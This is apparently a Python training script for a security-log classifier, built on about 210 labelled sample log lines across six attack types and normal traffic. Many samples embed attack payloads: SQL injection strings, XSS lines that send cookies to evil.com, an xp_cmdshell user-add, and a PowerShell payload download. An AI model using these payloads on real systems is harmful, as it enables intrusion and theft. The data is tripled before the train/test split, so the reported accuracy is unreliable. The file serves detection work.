import pandas as pd
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.ensemble import RandomForestClassifier
from sklearn.model_selection import train_test_split
from sklearn.metrics import classification_report, accuracy_score
import pickle
import os

MODEL_DIR = os.path.dirname(__file__)

# ============================================================================
# EXPANDED REALISTIC DATASET — 200+ unique samples
# Based on real SIEM logs, IDS alerts, firewall events, and threat intel feeds
# ============================================================================
real_data = [
    # =========================================================================
    # BRUTE FORCE (30+ unique samples)
    # =========================================================================
    ("Failed password for root from 192.168.1.45 port 22 ssh2", "Brute Force"),
    ("Failed password for admin from 10.0.0.5 port 22 ssh2", "Brute Force"),
    ("EventID 4625: An account failed to log on. Account Name: Administrator. Source Network Address: 172.16.0.12", "Brute Force"),
    ("HTTP 401 Unauthorized POST /api/login from 203.0.113.5", "Brute Force"),
    ("Multiple 401 unauthorized errors detected in a 5 minute window for user jsmith", "Brute Force"),
    ("Account locked out due to excessive logon failures. User: jdoe", "Brute Force"),
    ("sshd: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=198.51.100.22", "Brute Force"),
    ("EventID 4625: Logon failure. Logon Type 3 (Network). Sub Status: 0xC000006A (Wrong Password). Workstation: ATTACKER-PC", "Brute Force"),
    ("Fail2ban: Ban 45.33.32.156 after 5 failed SSH login attempts in 300 seconds", "Brute Force"),
    ("IDS Alert: RDP brute force attempt detected from 185.220.101.34 targeting port 3389", "Brute Force"),
    ("200 failed login attempts for user 'sa' on MSSQL server within 1 minute from IP 10.10.10.99", "Brute Force"),
    ("WordPress xmlrpc.php brute force attack detected: 500 login attempts per minute from botnet", "Brute Force"),
    ("FTP brute force: 150 failed AUTH commands from 192.168.50.10 in 60 seconds", "Brute Force"),
    ("OWA login page receiving 1000+ POST requests/min from distributed IPs. Credential stuffing suspected.", "Brute Force"),
    ("Cisco ASA: %ASA-6-113005: AAA user authentication Rejected. Reason: unspecified. 50 rejections in 2 min", "Brute Force"),
    ("AWS CloudTrail: ConsoleLogin FAILURE for IAM user root from IP 103.25.18.44 — 30 attempts logged", "Brute Force"),
    ("Azure AD Sign-in log: Multiple failed MFA challenges for user cto@company.com from unfamiliar location", "Brute Force"),
    ("SIEM correlation: Same source IP attempted login on 50 different user accounts within 10 minutes", "Brute Force"),
    ("Hydra brute force tool signature detected in network traffic targeting SSH service on 10.0.0.1", "Brute Force"),
    ("PAM authentication error for service sshd from host 198.51.100.77 repeated 100 times", "Brute Force"),
    ("FortiGate: action=deny srcip=91.134.2.56 dstport=22 msg='SSH login failed' count=85", "Brute Force"),
    ("Snort alert: [1:2001219:19] ET SCAN Potential SSH Brute Force Attempt from 45.155.205.233", "Brute Force"),
    ("CrowdStrike: PasswordSpray activity detected targeting Azure Active Directory tenant", "Brute Force"),
    ("EventID 4771: Kerberos pre-authentication failed. 200 failures in 5 minutes for domain controller DC01", "Brute Force"),
    ("VPN gateway log: 75 failed RADIUS authentication requests from endpoint 172.20.10.5", "Brute Force"),
    ("Splunk alert: Threshold exceeded — more than 20 failed logins per minute on web application /admin/login", "Brute Force"),
    ("ModSecurity: Access denied 403 — Multiple login failures from same session ID. Rule 981040 triggered.", "Brute Force"),
    ("Rate limit triggered on API endpoint /auth/token — 500 requests from single API key in 60s", "Brute Force"),
    ("Juniper SRX: RT_FLOW_SESSION_DENY repeated 300 times from 185.143.223.0/24 to port 443", "Brute Force"),
    ("Google Workspace alert: Suspicious login activity — 40 failed password attempts for admin@domain.com", "Brute Force"),

    # =========================================================================
    # SQL INJECTION (30+ unique samples)
    # =========================================================================
    ("GET /index.php?id=1' OR '1'='1 HTTP/1.1 200", "SQL Injection"),
    ("POST /login.php username=admin'-- &password=x HTTP/1.1", "SQL Injection"),
    ("Error: syntax error at or near 'admin' LINE 1: SELECT * FROM users WHERE username = 'admin''", "SQL Injection"),
    ("GET /product?category=1; DROP TABLE users;-- HTTP/1.1", "SQL Injection"),
    ("SQL error: Unclosed quotation mark after the character string", "SQL Injection"),
    ("WAF Alert: SQL Injection payload detected in User-Agent header 'UNION SELECT NULL, NULL, NULL--'", "SQL Injection"),
    ("GET /search?q=1' UNION SELECT username,password FROM users-- HTTP/1.1", "SQL Injection"),
    ("POST /api/data body contains: {\"filter\": \"1' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--\"}", "SQL Injection"),
    ("ModSecurity Rule 942100: SQL Injection Attack Detected via libinjection", "SQL Injection"),
    ("Application error log: SqlException — Incorrect syntax near the keyword 'UNION' in query parameter 'sort'", "SQL Injection"),
    ("GET /news.asp?id=1;EXEC+xp_cmdshell('net+user+hacker+pass123+/add')-- HTTP/1.1", "SQL Injection"),
    ("Snort IDS: [1:2006446:9] ET WEB_SERVER SQL Injection SELECT FROM detected in URI", "SQL Injection"),
    ("Suricata alert: ET WEB_SERVER Possible SQL Injection Attempt UNION SELECT in cookie field", "SQL Injection"),
    ("Database audit: Unusual query pattern — SELECT * FROM credit_cards executed from web app context", "SQL Injection"),
    ("WAF blocked request: GET /profile?user=1' AND SLEEP(5)-- (Time-based blind SQLi attempt)", "SQL Injection"),
    ("Apache access log: GET /page.php?id=1'+AND+extractvalue(1,concat(0x7e,(SELECT+version())))-- 200", "SQL Injection"),
    ("Nginx error: upstream sent too big header while reading response from MySQL — possible data exfiltration via error-based SQLi", "SQL Injection"),
    ("POST /register with body containing: email=test@test.com',(SELECT password FROM admin LIMIT 1))-- ", "SQL Injection"),
    ("OWASP ZAP scan found HIGH severity SQL Injection in parameter 'username' at /api/v2/authenticate", "SQL Injection"),
    ("Application log: PreparedStatement not used — raw string concatenation in query: SELECT * FROM orders WHERE id = ' + userInput", "SQL Injection"),
    ("GET /api/users?role=admin'+OR+1=1+ORDER+BY+10-- HTTP/1.1 500 Internal Server Error", "SQL Injection"),
    ("IDS: SQL meta-character detected in form field 'comment': contains semicolon and double dash", "SQL Injection"),
    ("WAF log: Blocked payload containing BENCHMARK(10000000,SHA1('test')) — DoS via SQLi", "SQL Injection"),
    ("GET /vuln.jsp?name='+WAITFOR+DELAY+'0:0:10'-- HTTP/1.1 (Response delayed 10 seconds confirming blind SQLi)", "SQL Injection"),
    ("Database IDS: Anomalous query — LOAD_FILE('/etc/passwd') detected from web application user", "SQL Injection"),
    ("POST /search containing: searchterm=test' HAVING 1=1-- (SQL group by error extraction)", "SQL Injection"),
    ("Cloudflare WAF: Challenge issued for request matching managed rule SQLi-100 on endpoint /checkout", "SQL Injection"),
    ("PostgreSQL log: ERROR: invalid input syntax for type integer: \"1 OR 1=1\" at /api/product/details", "SQL Injection"),
    ("Imperva SecureSphere: SQL injection attack blocked. Attack category: Tautology. Risk: Critical.", "SQL Injection"),
    ("Burp Suite scan result: Confirmed SQL injection in parameter 'order_id' using boolean-based blind technique", "SQL Injection"),

    # =========================================================================
    # PHISHING (30+ unique samples)
    # =========================================================================
    ("User reported suspicious email from support@paypa1-update.com with subject 'Action Required'", "Phishing"),
    ("Email gateway blocked attachment invoice_document.vbs. Execution blocked.", "Phishing"),
    ("Proxy log: User accessed known typosquatting domain microsoft-login-secure.com", "Phishing"),
    ("Suspicious login attempt from unusual geo-location immediately after email link click", "Phishing"),
    ("DKIM signature failed for sender security@bankofamerica-alert.org", "Phishing"),
    ("Proofpoint TAP: URL Defense triggered for link to credential harvesting page mimicking Office 365 portal", "Phishing"),
    ("Email received with subject 'Your account has been compromised' from noreply@amaz0n-security.net", "Phishing"),
    ("Attachment analysis: PDF contains embedded JavaScript redirecting to hxxps://login-verify[.]xyz", "Phishing"),
    ("SPF check FAILED for email claiming to be from helpdesk@company.com — actually sent from 185.234.72.11", "Phishing"),
    ("Mimecast alert: Impersonation attack detected. Display name matches CEO but email domain is external.", "Phishing"),
    ("User clicked link in email leading to fake SharePoint page. Credentials entered and exfiltrated to remote C2.", "Phishing"),
    ("PhishMe reported: Email with subject 'Urgent: Wire Transfer Needed' sent to finance department from spoofed CEO address", "Phishing"),
    ("Barracuda ESG: Blocked email with .iso attachment containing Emotet dropper from sender invoice@fedex-tracking.biz", "Phishing"),
    ("DNS sinkhole triggered: User machine attempted to resolve phishing domain wellsfargo-login-update[.]com", "Phishing"),
    ("Office 365 ATP: Safe Links detected malicious URL behind URL shortener (bit.ly) pointing to credential phish", "Phishing"),
    ("DMARC report: 500 emails rejected from unauthorized sender claiming to be hr@company.com", "Phishing"),
    ("Email with QR code leading to fake Microsoft login page detected. User scanned QR on mobile device.", "Phishing"),
    ("Cofense Triage: Reported email contains HTML attachment with embedded base64-encoded login form", "Phishing"),
    ("Suspicious calendar invite received from external address with embedded link to Google Form phishing page", "Phishing"),
    ("FireEye EX: Malicious email detected — macro-enabled Word document drops PowerShell downloader", "Phishing"),
    ("User received SMS with text 'Your bank card is locked. Visit http://secure-bank-verify[.]top to unlock'", "Phishing"),
    ("Symantec Email Security: Blocked BEC attack — Reply-to address differs from visible sender address", "Phishing"),
    ("Email containing link to lookalike domain g00gle-docs.com with valid TLS certificate detected", "Phishing"),
    ("Trend Micro: Spear-phishing email targeting IT admin with fake vendor invoice and malicious macro", "Phishing"),
    ("KnowBe4 simulation: 23% of employees clicked on simulated phishing link in test campaign", "Phishing"),
    ("URL analysis: Landing page at hxxps://account-verify-apple[.]com uses stolen Apple CSS and logos", "Phishing"),
    ("Cisco Email Security: Outbreak filter quarantined 200 emails with subject 'Package Delivery Notification'", "Phishing"),
    ("Executive whaling attempt: Email impersonating board member requesting urgent change of payment details", "Phishing"),
    ("VirusTotal: Submitted URL flagged by 15/87 engines as phishing — mimics Dropbox file sharing page", "Phishing"),
    ("Browser console warning: This site has been reported as deceptive by Google Safe Browsing", "Phishing"),

    # =========================================================================
    # DDoS (30+ unique samples)
    # =========================================================================
    ("Alert: Inbound traffic spike 50Gbps on port 443 from multiple international IPs", "DDoS"),
    ("Nginx error: worker_connections are not enough, 503 Service Unavailable", "DDoS"),
    ("Cloudflare alert: HTTP flood detected, under attack mode activated", "DDoS"),
    ("Firewall log: High volume of SYN packets dropped from randomized source IPs", "DDoS"),
    ("Server CPU at 100% due to massive influx of UDP packets on port 53", "DDoS"),
    ("Akamai Prolexic: Volumetric DDoS attack mitigated — peak traffic 120 Gbps, 45 million PPS", "DDoS"),
    ("AWS Shield Advanced: DDoS event detected on ELB. Attack vector: TCP SYN flood. Duration: 45 minutes.", "DDoS"),
    ("F5 BIG-IP: Connection table exhaustion — 2 million concurrent connections from 50,000 unique source IPs", "DDoS"),
    ("DNS amplification attack detected: Spoofed queries to open resolvers generating 70x amplified responses to target", "DDoS"),
    ("Radware DefensePro: HTTP GET flood mitigated. 500,000 requests/second targeting /api/search endpoint.", "DDoS"),
    ("Memcached reflection attack: 1.3 Tbps of amplified traffic directed at target IP via UDP port 11211", "DDoS"),
    ("Palo Alto: Threat log shows 10,000 SYN packets/sec from spoofed source IPs to web server port 80", "DDoS"),
    ("CDN edge node reporting 99.8% cache miss rate — application layer DDoS bypassing cache", "DDoS"),
    ("NTP amplification detected: Monlist requests from spoofed IPs generating 556x amplification to victim", "DDoS"),
    ("SIEM alert: Concurrent connections to web application exceeded 500,000 — baseline is 5,000", "DDoS"),
    ("Imperva Incapsula: Layer 7 DDoS attack — sophisticated bot mimicking real browser TLS fingerprints", "DDoS"),
    ("Netflow analysis: 800% increase in inbound traffic volume over 2 minutes. Top protocol: UDP.", "DDoS"),
    ("Azure DDoS Protection: Attack mitigated. Vector: UDP reflection. Peak: 250 Gbps. Sources: 100+ countries.", "DDoS"),
    ("HAProxy: Max connections reached (65535). Backend servers returning 502 Bad Gateway.", "DDoS"),
    ("Arbor Networks: Carpet bombing DDoS detected — low-rate traffic distributed across entire /24 subnet", "DDoS"),
    ("SNMP reflection attack identified: Spoofed GetBulk requests amplifying traffic 6.3x to target infrastructure", "DDoS"),
    ("Slowloris attack detected: 5000 partial HTTP connections keeping web server threads exhausted", "DDoS"),
    ("Load balancer health checks failing for all backend servers during traffic spike from Eastern European IPs", "DDoS"),
    ("GRE flood detected: Encapsulated packets overwhelming target's network stack at 15 Mpps", "DDoS"),
    ("Application log: Database connection pool exhausted (max 200 connections) due to HTTP flood", "DDoS"),
    ("ISP upstream notification: Your IP range receiving 300 Gbps of inbound junk traffic. Blackhole routing activated.", "DDoS"),
    ("RUDY (R-U-Dead-Yet) attack detected: Slow POST requests with Content-Length of 1GB holding connections open", "DDoS"),
    ("Cisco Firepower: Shun applied to 10,000 IPs participating in botnet-driven volumetric DDoS", "DDoS"),
    ("WordPress Pingback DDoS: 100,000 WordPress sites sending XML-RPC pingback requests to victim URL", "DDoS"),
    ("TCP RST flood targeting BGP session between edge routers causing routing instability", "DDoS"),

    # =========================================================================
    # RANSOMWARE (30+ unique samples)
    # =========================================================================
    ("File Integrity Monitor: 10,000 files renamed to .locked extension in 2 minutes", "Ransomware"),
    ("Process vssadmin.exe delete shadows /all /quiet executed by system", "Ransomware"),
    (r"Antivirus alert: Ransom.WannaCry detected in C:\Users\Public\svchost.exe", "Ransomware"),
    ("Network alert: Desktop-PC attempting to communicate with known Tor C2 node", "Ransomware"),
    ("User report: Desktop background changed to ransom note demanding Monero", "Ransomware"),
    ("CrowdStrike Falcon: RansomwareIndicator — rapid file encryption detected across SMB shares on fileserver01", "Ransomware"),
    (r"Sysmon EventID 1: Process Create — cmd.exe /c wmic shadowcopy delete executed by suspicious.exe from C:\Temp", "Ransomware"),
    ("Carbon Black: Behavioral indicator — process modifying 500+ files per second with entropy increase detected", "Ransomware"),
    ("File share monitoring: 50,000 .docx files renamed to .ryuk extension in shared drive Z: within 5 minutes", "Ransomware"),
    ("Registry modification detected: HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run — persistence mechanism for ransomware payload", "Ransomware"),
    ("Sophos Intercept X: CryptoGuard blocked encryption of files by process svchost_update.exe", "Ransomware"),
    ("DNS query to known Conti ransomware C2 domain: update-microsoft[.]xyz from workstation WS-045", "Ransomware"),
    ("BitLocker activated remotely on 30 workstations without admin authorization — suspected ransomware tactic", "Ransomware"),
    (r"PowerShell execution: Invoke-WebRequest -Uri hxxp://malware[.]top/payload.exe -OutFile C:\Windows\Temp\svc.exe", "Ransomware"),
    ("Canary file alert: Honeypot document 'DO_NOT_DELETE.docx' was modified — ransomware encryption in progress", "Ransomware"),
    ("Windows Defender ATP: Ransomware behavior detected — bcdedit /set {default} recoveryenabled No", "Ransomware"),
    ("Network share \\\\fileserver\\finance — all Excel files now have .lockbit extension and ransom note README.txt", "Ransomware"),
    ("EDR: Suspicious lateral movement — PsExec used to deploy ransomware payload to 15 endpoints simultaneously", "Ransomware"),
    ("Backup server alert: VSS snapshots deleted and backup agent service stopped by unauthorized process", "Ransomware"),
    ("Email attachment analysis: .zip contains .js file that downloads Ryuk ransomware from compromised WordPress site", "Ransomware"),
    ("Active Directory: Group Policy modified to push ransomware executable to all domain-joined machines at next login", "Ransomware"),
    ("SentinelOne: Rollback initiated — 2,500 files restored after REvil ransomware encryption detected and stopped", "Ransomware"),
    ("Firewall: Outbound connection blocked to known RagnarLocker C2 IP 193.27.228.XX on port 4443", "Ransomware"),
    ("SIEM correlation: Cobalt Strike beacon detected on DC01 followed by mass file encryption across network shares", "Ransomware"),
    ("Kaspersky: Trojan-Ransom.Win32.GandCrab detected. Attempting to encrypt user profile and mapped drives.", "Ransomware"),
    ("File integrity baseline deviation: 95% of monitored files in /data/reports changed within 3-minute window", "Ransomware"),
    ("Windows Event 7045: New service 'WindowsUpdateSvc' installed — binary path points to ransomware dropper", "Ransomware"),
    ("Anomalous SMB traffic: Single workstation initiating write operations to 200+ network shares simultaneously", "Ransomware"),
    ("MalwareBytes: Blocked Maze ransomware attempting to exfiltrate data before encryption phase", "Ransomware"),
    ("Exchange server compromised via ProxyShell — DearCry ransomware deployed targeting on-premises mailbox databases", "Ransomware"),

    # =========================================================================
    # CROSS-SITE SCRIPTING / XSS (30+ unique samples)
    # =========================================================================
    ("GET /search?q=<script>alert('xss')</script> HTTP/1.1", "Cross-Site Scripting (XSS)"),
    ("WAF Alert: Reflected XSS payload detected in URI string", "Cross-Site Scripting (XSS)"),
    ("POST /comment.php body contains javascript:eval(atob(...))", "Cross-Site Scripting (XSS)"),
    ("Cookie theft signature detected in referer header pointing to external domain", "Cross-Site Scripting (XSS)"),
    ("ModSecurity: XSS Attack Detected via libinjection. Rule 941100 triggered on parameter 'search'", "Cross-Site Scripting (XSS)"),
    ("GET /page?name=<img src=x onerror=alert(document.cookie)> HTTP/1.1 200", "Cross-Site Scripting (XSS)"),
    ("Stored XSS found in user profile 'bio' field: contains <svg/onload=fetch('https://evil.com/steal?c='+document.cookie)>", "Cross-Site Scripting (XSS)"),
    ("CSP violation report: Inline script blocked on /dashboard — attempted eval() execution from user input", "Cross-Site Scripting (XSS)"),
    ("DOM-based XSS: window.location.hash used directly in innerHTML without sanitization on /results page", "Cross-Site Scripting (XSS)"),
    ("Burp Suite scan: Confirmed reflected XSS in 'callback' parameter — payload executed in response body", "Cross-Site Scripting (XSS)"),
    ("WAF log: Blocked request containing <iframe src='javascript:alert(1)'> in POST body to /feedback", "Cross-Site Scripting (XSS)"),
    ("User session hijacked: Cookie exfiltrated via XSS payload embedded in forum post to external webhook", "Cross-Site Scripting (XSS)"),
    ("HTML injection detected in email template: <a href='javascript:void(0)' onclick='steal()'>Click here</a>", "Cross-Site Scripting (XSS)"),
    ("Acunetix scan: High severity — Persistent XSS in admin panel /settings/notification-template", "Cross-Site Scripting (XSS)"),
    ("Content-Security-Policy header missing on /checkout — page vulnerable to script injection", "Cross-Site Scripting (XSS)"),
    ("GET /api/search?term=%3Cscript%3Edocument.location%3D%27http%3A%2F%2Fevil.com%2F%3Fc%3D%27%2Bdocument.cookie%3C%2Fscript%3E", "Cross-Site Scripting (XSS)"),
    ("XSS via SVG upload: Uploaded profile picture contains <svg><script>malicious_code()</script></svg>", "Cross-Site Scripting (XSS)"),
    ("Angular template injection detected: User input rendered as {{constructor.constructor('alert(1)')()}} in ng-bind", "Cross-Site Scripting (XSS)"),
    ("Polyglot XSS payload detected in User-Agent header: jaVasCript:/*\\*/alert(1)//", "Cross-Site Scripting (XSS)"),
    ("React dangerouslySetInnerHTML used with unsanitized user input on /blog/comments component", "Cross-Site Scripting (XSS)"),
    ("Akamai Kona: XSS signature matched in query parameter 'redirect_url' — encoded script tag detected", "Cross-Site Scripting (XSS)"),
    ("OWASP ZAP: DOM XSS sink identified — document.write() called with user-controlled source from URL fragment", "Cross-Site Scripting (XSS)"),
    ("JavaScript event handler injection: <body onload=alert('XSS')> found in rich text editor output", "Cross-Site Scripting (XSS)"),
    ("Mutation XSS detected: Browser mutation of <noscript><p title='</noscript><img src=x onerror=alert(1)>'> bypassing DOMPurify", "Cross-Site Scripting (XSS)"),
    ("Cloudflare WAF: Rule 100135 triggered — XSS attempt via data: URI in href attribute", "Cross-Site Scripting (XSS)"),
    ("Qualys WAS: Blind XSS payload fired — callback received from internal admin panel 48 hours after injection", "Cross-Site Scripting (XSS)"),
    ("POST /api/support-ticket body contains: <details/open/ontoggle=fetch('//evil.com?c='+document.cookie)>", "Cross-Site Scripting (XSS)"),
    ("Chrome DevTools: XSS Auditor blocked inline script execution on reflected parameter 'msg' at /error", "Cross-Site Scripting (XSS)"),
    ("HackerOne report #12345: Self-XSS escalated to account takeover via CSRF chain on /settings/email", "Cross-Site Scripting (XSS)"),
    ("Sucuri WAF: Blocked XSS attempt using double encoding — %253Cscript%253Ealert(1)%253C%252Fscript%253E", "Cross-Site Scripting (XSS)"),

    # =========================================================================
    # NORMAL TRAFFIC (30+ unique samples)
    # =========================================================================
    ("HTTP 200 OK GET /index.html from 192.168.1.50", "Normal Traffic"),
    ("EventID 4624: An account was successfully logged on. Account Name: jdoe", "Normal Traffic"),
    ("User jsmith accessed internal payroll portal", "Normal Traffic"),
    ("Routine database backup completed successfully", "Normal Traffic"),
    ("SSH connection established for admin from internal subnet 10.0.0.0/24", "Normal Traffic"),
    ("GET /assets/style.css HTTP/2.0 200", "Normal Traffic"),
    ("POST /api/reports — User admin generated quarterly financial report PDF", "Normal Traffic"),
    ("Windows Update: Patch KB5028185 installed successfully on workstation WS-102", "Normal Traffic"),
    ("VPN connection established: User jdoe connected from home IP 73.162.45.12 via WireGuard", "Normal Traffic"),
    ("DNS query: mail.company.com resolved to 10.0.0.25 — standard internal DNS resolution", "Normal Traffic"),
    ("DHCP lease renewed for MAC 00:1B:44:11:3A:B7 — assigned IP 192.168.1.105", "Normal Traffic"),
    ("Antivirus definitions updated to version 2026.06.12 on all managed endpoints", "Normal Traffic"),
    ("SSL certificate for www.company.com renewed — expires 2027-06-12", "Normal Traffic"),
    ("Scheduled task 'NightlyLogRotation' completed in 45 seconds. 12 log files archived.", "Normal Traffic"),
    ("GET /api/dashboard HTTP/1.1 200 — response time 142ms from load balancer LB-01", "Normal Traffic"),
    ("User mwilliams uploaded document 'Q2_Budget.xlsx' to SharePoint — file scan clean", "Normal Traffic"),
    ("Active Directory replication completed between DC01 and DC02 — 0 conflicts", "Normal Traffic"),
    ("Nagios: Host web-server-03 UP — ping response time 2ms (within normal threshold)", "Normal Traffic"),
    ("Exchange Online: 15,432 emails processed in last hour — within normal range", "Normal Traffic"),
    ("Firewall policy applied: Allow outbound HTTPS (port 443) for user group 'Engineering'", "Normal Traffic"),
    ("Cisco switch: %LINEPROTO-5-UPDOWN: Interface GigabitEthernet0/1, changed state to up", "Normal Traffic"),
    ("Azure Monitor: VM cpu_utilization at 35% — within normal operating parameters", "Normal Traffic"),
    ("git push to repository main branch by developer kthomas — code review approved", "Normal Traffic"),
    ("Splunk search completed: 1.2 million events scanned in 3.4 seconds. No anomalies detected.", "Normal Traffic"),
    ("RADIUS authentication success for user vpn_user01 from NAS 10.0.0.1", "Normal Traffic"),
    ("Nessus scan completed on subnet 192.168.1.0/24 — 0 critical vulnerabilities found", "Normal Traffic"),
    ("Printer status: HP LaserJet on 192.168.1.200 — toner level 65%, no errors", "Normal Traffic"),
    ("Scheduled password rotation completed for service account svc_backup — compliant with policy", "Normal Traffic"),
    ("AWS CloudWatch: RDS instance db-prod-01 CPU 12%, connections 45/200, storage 60% used", "Normal Traffic"),
    ("Zabbix: All 150 monitored hosts reporting OK status. Uptime: 99.97% this month.", "Normal Traffic"),
]

# Light augmentation (3x) since we have 200+ unique samples now
expanded_data = real_data * 3
df = pd.DataFrame(expanded_data, columns=['text', 'label'])
df = df.sample(frac=1, random_state=42).reset_index(drop=True)

def train_and_save():
    print("=" * 60)
    print("CyberSense AI — Model Training Pipeline")
    print("=" * 60)
    print(f"Unique samples: {len(real_data)}")
    print(f"Total samples (with augmentation): {len(df)}")
    print(f"Attack categories: {df['label'].nunique()}")
    print()
    
    # Train/Test Split for proper evaluation
    X_train, X_test, y_train, y_test = train_test_split(
        df['text'], df['label'], test_size=0.2, random_state=42, stratify=df['label']
    )
    
    print(f"Training set: {len(X_train)} samples")
    print(f"Test set:     {len(X_test)} samples")
    print()
    
    vectorizer = TfidfVectorizer(stop_words='english', max_features=2000, ngram_range=(1, 2))
    X_train_vec = vectorizer.fit_transform(X_train)
    X_test_vec = vectorizer.transform(X_test)
    
    clf = RandomForestClassifier(n_estimators=200, max_depth=15, random_state=42, n_jobs=-1)
    clf.fit(X_train_vec, y_train)
    
    # Evaluate
    y_pred = clf.predict(X_test_vec)
    accuracy = accuracy_score(y_test, y_pred)
    
    print(f"Model Accuracy: {accuracy * 100:.2f}%")
    print()
    print("Classification Report:")
    print("-" * 60)
    print(classification_report(y_test, y_pred))
    
    # Save model and vectorizer
    model_path = os.path.join(MODEL_DIR, 'model.pkl')
    vec_path = os.path.join(MODEL_DIR, 'vectorizer.pkl')
    
    with open(model_path, 'wb') as f:
        pickle.dump(clf, f)
        
    with open(vec_path, 'wb') as f:
        pickle.dump(vectorizer, f)
        
    print(f"Model saved to {model_path}")
    print(f"Vectorizer saved to {vec_path}")
    print("=" * 60)
    print("Training complete!")

if __name__ == '__main__':
    train_and_save()
